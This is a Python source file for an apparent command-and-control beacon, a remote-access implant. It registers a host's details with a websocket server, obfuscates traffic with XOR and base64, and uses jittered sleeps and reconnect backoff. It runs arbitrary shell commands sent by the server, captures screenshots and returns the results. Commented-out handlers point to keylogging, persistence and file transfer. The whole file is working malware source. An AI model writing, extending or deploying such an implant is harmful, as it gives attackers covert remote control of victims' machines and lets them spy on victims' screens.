import asyncio
import base64
import io
import json
import logging
import os
import platform
import random
import socket
import subprocess
import threading
import uuid
from dataclasses import dataclass, field
from typing import Any

import psutil
import websockets
from websockets.asyncio.client import connect
import base64
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s %(levelname)s: %(message)s",
)
logger = logging.getLogger("beacon")

def xor_bytes(data: bytes, key: str | bytes) -> bytes:
    if isinstance(key, str):
        key = key.encode()
    if not key:
        raise ValueError("key must not be empty")
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

def encode(payload: str, key: str) -> str:
    raw = payload.encode("utf-8")
    xored = xor_bytes(raw, config.xor_key)
    return base64.b64encode(xored).decode('ascii')

def decode(payload: str, key: str) -> str:
    xored = base64.b64decode(payload)
    raw = xor_bytes(xored, config.xor_key)
    return raw.decode("utf-8")

def pack(msg_type: str, payload: dict[str, Any]) -> str:
    raw = json.dumps({"type": msg_type, "payload": payload})
    return encode(raw, config.xor_key)

def unpack(raw: str) -> dict[str, Any]:
    decoded = decode(raw, config.xor_key)
    return json.loads(decoded)

def jittered_sleep() -> float:
    jitter= config.sleep_interval * config.jitter_percent
    return config.sleep_interval + random.uniform (-jitter, jitter)
    
@dataclass
class BeaconConfig:
    server_url: str = os.environ.get("C2_SERVER_URL",
                                     "ws://localhost:8000/ws/beacon")
    xor_key: str = os.environ.get("C2_XOR_KEY",
                                  "123456789")
    print(repr(xor_key))
    sleep_interval: float = float(os.environ.get("C2_SLEEP", "3.0"))
    jitter_percent: float = float(os.environ.get("C2_JITTER", "0.3"))
    reconnect_base: float = 2.0
    reconnect_max: float = 300.0
    beacon_id: str = field(default_factory=lambda: str(uuid.uuid4()))


config = BeaconConfig()

    
def collect_system_info() -> dict[str, Any]:
        return {
            "id": config.beacon_id,
            "hostname" : socket.gethostname(),
            "os" : f"{platform.system()} {platform.release()}",
            "username": os.getenv("USER", os.getenv("USERNAME", "unknown")),
            "pid" : os.getpid(),
            "internal_ip" : _get_internal_ip(),
            "arch" : platform.machine(), 
        }
def _get_internal_ip() -> str:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.connect(("10.255.255.255", 1))
            ip = sock.getsockname()[0]
            sock.close
            return ip
        except OSError:
            return "127.0.0.1"


    
async def handle_shell(args: str | None) -> dict[str, Any]:
        if not args:
            return {"output": None, "error": "No command provided"}
        proc = await  asyncio.create_subprocess_shell(
            args,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        stdout, stderr = await proc.communicate()
        return{
            "output": stdout.decode("utf-8", errors="replace"),
            "error": stderr.decode("utf-8", errors="replace") or None,
        }
        
async def handle_sysinfo(_args: str | None) -> dict[str, Any]:
        mem = psutil.virtual_memory()
        disk_info=[]
        for part in psutil.disk_partitions():
            try:
                usage= psutil.disk_usage(part.mountpoint)
                disk_info.append({
                    "device":part.device,
                    "mountpoint":part.mountpoint,
                    "total_gb":round(usage.total / (1024**3), 2),
                    "used_percent": usage.percent,
                })
            except PermissionError:
                continue
        net_info = {}
        for iface, addrs in psutil.net_if_addrs().items():
            for addr in addrs:
                if addr.family == socket.AF_INET:
                    net_info[iface] = addr.address
        return {
            "output":
                json.dumps({
                "os": f"{platform.system()} {platform.release()}",
                "hostname": socket.gethostname(),
                "username": os.getenv("USER", os.getenv("USERNAME", "unknown")),
                "arch": platform.machine(),
                "cpu_count": psutil.cpu_count(),
                "cpu_percent": psutil.cpu_percent(interval=0.5),
                "memory_total_gb": round(mem.total / (1024**3), 2),
                "memory_available_gb": round(mem.available / (1024**3), 2),
                "memory_percent": mem.percent,
                "disks": disk_info,
                "network": net_info,  
                }, indent = 2),
                "error":None,
        }
async def handle_screenshot(_args: str|None) -> dict[str, Any]:
        try:
            import mss
            with mss.mss() as sct:
                monitor = sct.monitors[0]
                screenshot = sct.grab(monitor)
                png_bytes= mss.tools.to_png(screenshot.rgb, screenshot.size)
                
            return {
                "output":
                json.dumps({
                    "format": "png",
                    "content": base64.b64encode(png_bytes).decode("ascii"),
                    "width": screenshot.width,
                    "height": screenshot.height,
            }),
            "error": None,   
            }    
        except Exception as exc:
            return {"output": None, "error": f"Screenshot failed: {exc}"}
        
COMMAND_HANDLERS = {
        "shell": handle_shell,
        "sysinfo": handle_sysinfo,
        #"proclist": handle_proclist,
        #"upload": handle_upload,
        #"download": handle_download,
        "screenshot": handle_screenshot,
        #"keylog_start": handle_keylog_start,
        #"keylog_stop": handle_keylog_stop,
        #"persist": handle_persist,
       # "sleep": handle_sleep,
    }

async def dispatch(command: str, args: str | None) -> dict[str, Any]:
        print("dispatch command reached")
        handler = COMMAND_HANDLERS.get(command)
        print(handler)
        if handler is None:
            return {"output":None, "error" : f"Unkown Command: {command}"}
        return await handler(args)


async def heartbeat_loop(ws: Any) -> None:
    
    while True:
        try:
            msg= pack("HEARTBEAT", {"id":config.beacon_id})
            await ws.send(msg)
            await asyncio.sleep(jittered_sleep())
        except Exception:
            break    
        
        
async def main()-> None:
        backoff=config.reconnect_base
        
        while True:
            try:
                logger.info("Connecting to %s", config.server_url)
                
                async with connect(config.server_url) as ws:
                    sysinfo=collect_system_info()
                    await ws.send(pack("REGISTER", sysinfo))
                    logger.info("Registered as %s", config.beacon_id)
                    
                    backoff= config.reconnect_base
                    
                    heartbeat_task = asyncio.create_task(heartbeat_loop(ws))
                    try:
                        while True:
                            raw = await ws.recv()
                            message = unpack(raw)
                            
                            if message.get("type") == "TASK":
                                payload = message["payload"]
                                task_id = payload["id"]
                                command = payload["command"]
                                args = payload.get("args")
                                logger.info("EXECUTING: %s %s", command, args or "")
                                result = await dispatch(command, args)
                                
                                response = pack(
                                    "RESULT", {
                                        "task_id": task_id,
                                        "output": result.get("output"),
                                        "error": result.get("error"),
                                        
                                    }
                                )
                                await ws.send(response)
                                
                            await asyncio.sleep(jittered_sleep())
                    finally:
                        heartbeat_task.cancel()
                        
            except (
                ConnectionRefusedError, websockets.exceptions.ConnectionClosed, OSError,
            ) as exc:
                logger.warning("connection lost: %s", exc)
                logger.info("recconecting in %.1fs", backoff)
                await asyncio.sleep(backoff)
                backoff = min(backoff*2, config.reconnect_max)
if __name__ == '__main__':
    asyncio.run(main())